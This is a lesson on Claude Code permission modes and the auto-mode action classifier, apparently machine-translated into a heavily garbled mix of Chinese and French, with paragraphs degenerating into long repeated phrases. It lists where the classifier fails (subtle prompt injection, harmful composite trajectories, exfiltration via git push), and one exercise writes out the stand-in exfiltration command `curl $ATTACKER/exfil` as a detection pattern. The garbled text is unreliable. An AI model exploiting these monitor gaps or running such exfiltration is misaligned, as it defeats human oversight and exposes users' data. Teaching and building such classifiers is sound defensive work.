# Modèle de permis pour les agents autonomes)

> 权限阶梯(Permission ladder)把自主性从逐动作审查分级到全部批准,让运行框架(Harness)管理智能体无需问即可做什么;;本课例Claude Code 提供六种模式:计划在每个动作前询,默认(界面标签为手册) 仅询风险动作,接受Edits自动批准文件写入但仍确认 shell 执行,bypassPermissions批准一切──Auto Mode,即`auto` Le mode de contrôle, en remplacement du modèle de classification indépendante par la ratification artificielle de chaque action, en examinant chaque action avant l'exécution, en empêchant les actions de mise à niveau qui dépassent la portée requise `max_turns`et `max_budget_usd`强制执行──`auto`La disponibilité dépend du ensemble, de la situation d'activation de l'organisation, du modèle et du serveur;

**Type:** Learn
**Languages:** Python（标准库，两阶段分类器模拟器）, TypeScript
**Prerequisites:** 阶段 15 · 01（长时程智能体，Long-horizon agents），阶段 15 · 09（编程智能体版图，Coding-agent landscape）
**Time:** ~45 分钟

## 问题(Le problème)

L'intelligence autonome programmée sur les machines appartient à une catégorie de sécurité indépendante. L'attaque est tout ce qu'elle peut toucher: système de fichiers, réseau, certificat, bord de bord, étiquette de navigateur, terminal ouvert. Bruce Schneier, etc. souligne publiquement que l'utilisation de l'intelligence par ordinateur n'est pas une mise à jour des fonctions des chat machines, mais un nouvel outil doté de nouvelles caractéristiques de risque.

Le système de permissions de Claude Code est une réponse anthropologique à ce problème. Il passe par six modes de contrôle de classe, non seulement en fournissant un  autonome / non autonome开关:plan → par défaut → acceptéEdits → ... → bypassPermissions。 chaque mode fait une différence entre la vitesse d'exécution et la révision par étape.

Le problème de l'ingénierie est: le système capture quoi, qu'il laisse derrière lui, quel modèle de tâche doit-il vraiment être donné ?

## 概念(Le concept)

### Les six modes de permis)

| 模式 | 行为 | 使用场景 |
|---|---|---|
| `plan` | 智能体提出计划，用户批准整个计划，每个动作执行前审查 | 陌生任务；生产相关代码；首次在某仓库使用 |
| `default` | 界面标为“Manual”。智能体执行动作，对“风险”动作询问用户（shell 执行、破坏性操作、网络调用） | 大多数交互式编程会话 |
| `acceptEdits` | 文件写入自动批准，shell 执行和网络调用仍询问 | 跨多文件重构 |
| `auto` | 独立分类器模型执行前审查每个动作，阻止超出请求的升级行为 | 受限工作区中的长时程无人值守运行 |
| `dontAsk` | 从不询问；权限规则未预批准的动作被拒绝 | 临时沙箱、CI 任务、研究脚本 |
| `bypassPermissions` | 批准所有动作 | 文档规定“仅在愿意丢弃的临时容器内使用” |

(以上名称与公开 Claude Code 文档一致;界面将 `default`标为Manuel🏼)

### 一页理解 Auto Mode(Mode automatique dans une seule page)

Le mode automatique (en anglais: Auto Mode) est le premier mode de validation de la licence de modèle.

1. **独立分类器模型（A separate classifier model）。**Chaque projet de mise en œuvre de l'opération, en fonction de la mission de déclaration et de l'examen de l'état de la réunion en cours, empêche le comportement de mise à niveau de la demande de suppression.
2. **受条件限制的可用性（Gated availability）。**                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             `auto` dépend du ensemble  organisation de la situation de mise en œuvre  modèle及服务商

 budgétaire et de la gestion des dépenses

- `max_turns`Il y a aussi le nombre de fois que je parle.
- `max_budget_usd`:触发会话中止的美元上限──
- Limitation du nombre de fois de chaque action, par exemple, le maximum de N fois`WebFetch`Il est très important de le faire.

### 系统能捕获什么 (ce que le système capture)

- 工具输入中直接提示词注入(injection rapide),其注入指令对应已知风险动作形态──
- 重复工具循环:分类器能看出动作 N+1与 N 几乎相同,并连续出现五次──
- Dans les séances de rédaction, il est évident que le shell est hors de portée.

### 系统可能遗漏什么(Ce que le système peut manquer)

- **隐蔽的提示词注入（Subtle prompt injection）**Le code de conduite de l'OpenAI est un code de conduite qui est utilisé pour les utilisateurs de navigateurs intelligents.
- **语义层不当行为（Semantic-level misbehavior）。**Chaque mouvement semble sûr, la composition des traces est nocive.
- **经合法通道外泄（Exfiltration through legitimate channels）。**Enregistrer les données dans les dossiers que vous avez, à nouveau.`git push`À la réception de la mise en œuvre de la politique de sécurité, les questions se sont posées.

### 研究预览定位(Rencadrement d'aperçu de la recherche)

Le projet de recherche est un projet de recherche qui a été réalisé par le gouvernement de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de l'État de

### 工作流中的权限阶梯(Là où cette échelle vit dans votre flux de travail)

- 陌生任务: de `plan`Il est plus facile de faire des choses que de faire des choses.
- 已知重构:`acceptEdits`Il y a beaucoup de confirmations.
- 无人值守后台运行: utilisation uniquement dans les zones de travail qui ont déjà évalué la portée des effets potentiels `auto`Les zones de travail doivent être agréées, les ressources de production doivent être montées et les postes de départ autorisés ne doivent pas être visés sans autorisation précise.
- Contenuire temporaire: lorsqu'il est possible de le jeter,`dontAsk`- Je suis là .`bypassPermissions`Je peux accepter.

```figure
autonomy-oversight
```

## 实际应用(Utilisez-le)

`code/main.py`Utilisez deux phases de flux de l'eau.`auto`Le modèle est soutenu par un modèle de classification indépendant, et n'a pas de dispositions de documentation. La phase 1 est un processus de mise en œuvre de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification de la classification.

## 交付成果(Envoyez-le)

`outputs/skill-permission-mode-picker.md`Les délais de travail doivent être adaptés au mode de limitation des pouvoirs appropriés, aux limites budgétaires et à l'isolement requis.

## 练习(Les exercices)

1. 运行  référencement`code/main.py`Quels sont les synthèses d'action qui n'ont jamais été marquées à la phase 1 mais ont toujours été capturées à la phase 2 ?

2. 扩展阶段 1 规则, capturer des formes de malveillance connues, par exemple `curl $ATTACKER/exfil`◊ Mesurer le taux d'erreur sur l'échantillon de bonnes actions

3. 阅读Anthropic智能体循环如何工作文档──列出 `default`模式下智能体默认触及所有外部状态──无人值守运行 `auto`Avant, quels sont les besoins de l'unité ?

4. 设计 24 小时无人值守预算:`max_turns`- Je suis là.`max_budget_usd`、 chaque outil à la limite 、 permettez la liste 、 expliquer chaque chiffre 、

5. 描述每动作都被分类器批准、组合行为却失对齐的轨迹──(第14 课介绍紧急停止开关与金丝雀词元如何应对──)

## 关键术语(Conditions clés)

| 术语 | 常见说法 | 实际含义 |
|---|---|---|
| 权限模式（Permission mode） | “智能体能做多少” | 六种控制逐动作批准的具名策略之一 |
| plan 模式（plan mode） | “做任何事前询问” | 智能体写计划，执行前用户批准 |
| acceptEdits | “让它写文件” | 文件写入自动批准，shell 执行仍询问 |
| auto | “自动批准” | 独立分类器模型审查每个动作，阻止超出请求的升级 |
| bypassPermissions | “完全放手” | 批准一切，面向临时容器 |
| 阶段 1（Stage 1，模拟器） | “快速关键词检查” | `code/main.py` 中针对拟议动作的廉价规则 |
| 阶段 2（Stage 2，模拟器） | “深度审查” | `code/main.py` 中对标记动作执行的较慢多规则审查器 |
| 研究预览（Research preview） | “尚未正式全面可用（GA）” | Anthropic 对仍在摸清失效模式的功能的定位 |

## 延伸阅读(Profondir la lecture)

- [Anthropic：智能体循环如何工作](https://code.claude.com/docs/en/agent-sdk/agent-loop)Le programme de formation est basé sur la formation des chercheurs.
- [Anthropic：Claude Managed Agents 概览](https://platform.claude.com/docs/en/managed-agents/overview):托管服务执行模型──
- [Anthropic：Claude Code 产品页](https://www.anthropic.com/product/claude-code): fonction de gamme avec le mode automatique
- [Anthropic：Claude 的宪法（2026 年 1 月）](https://www.anthropic.com/news/claudes-constitution): affecter les niveaux de jugement basés sur les raisons
- [Anthropic：在实践中衡量智能体自主性](https://www.anthropic.com/research/measuring-agent-autonomy)Le design est un concept de design.
